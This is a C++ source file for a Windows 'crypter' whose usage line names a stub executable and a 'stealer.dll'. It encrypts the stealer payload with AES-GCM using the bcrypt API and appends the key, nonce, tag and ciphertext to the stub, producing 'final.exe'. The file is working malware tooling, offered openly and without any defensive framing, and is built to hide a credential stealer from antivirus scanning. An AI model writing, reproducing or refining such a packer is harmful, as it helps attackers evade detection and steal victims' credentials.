#include <windows.h>
#include <bcrypt.h>
#include <cstdio>
#include <vector>
#pragma comment(lib,"bcrypt.lib")

int main(int argc, char** argv) {
    if (argc < 3) { printf("crypt <stub.exe> <stealer.dll>\n"); return 1; }
    auto read = [](const char* p, std::vector<BYTE>& v) {
        FILE* f = fopen(p, "rb"); if (!f) return false;
        fseek(f, 0, SEEK_END); v.resize(ftell(f)); fseek(f, 0, SEEK_SET);
        size_t r = fread(v.data(), 1, v.size(), f); fclose(f); return r == v.size();
    };
    std::vector<BYTE> stub, pl;
    if (!read(argv[1], stub) || !read(argv[2], pl)) return 2;

    BYTE key[32], nonce[12], tag[16];
    BCryptGenRandom(0, key, 32, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    BCryptGenRandom(0, nonce, 12, BCRYPT_USE_SYSTEM_PREFERRED_RNG);

    BCRYPT_ALG_HANDLE a; BCRYPT_KEY_HANDLE k;
    BCryptOpenAlgorithmProvider(&a, BCRYPT_AES_ALGORITHM, 0, 0);
    BCryptSetProperty(a, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                      sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
    BCryptGenerateSymmetricKey(a, &k, 0, 0, key, 32, 0);
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai; BCRYPT_INIT_AUTH_MODE_INFO(ai);
    ai.pbNonce = nonce; ai.cbNonce = 12; ai.pbTag = tag; ai.cbTag = 16;
    std::vector<BYTE> ct(pl.size()); ULONG o = 0;
    if (BCryptEncrypt(k, pl.data(), (ULONG)pl.size(), &ai, 0, 0, ct.data(), (ULONG)ct.size(), &o, 0) < 0) return 3;

    FILE* f = fopen("final.exe", "wb");
    fwrite(stub.data(), 1, stub.size(), f);
    fwrite(key, 1, 32, f); fwrite(nonce, 1, 12, f); fwrite(tag, 1, 16, f);
    DWORD n = (DWORD)pl.size(); fwrite(&n, 4, 1, f);
    fwrite(ct.data(), 1, o, f);
    fclose(f);
    printf("final.exe written\n");
    return 0;
}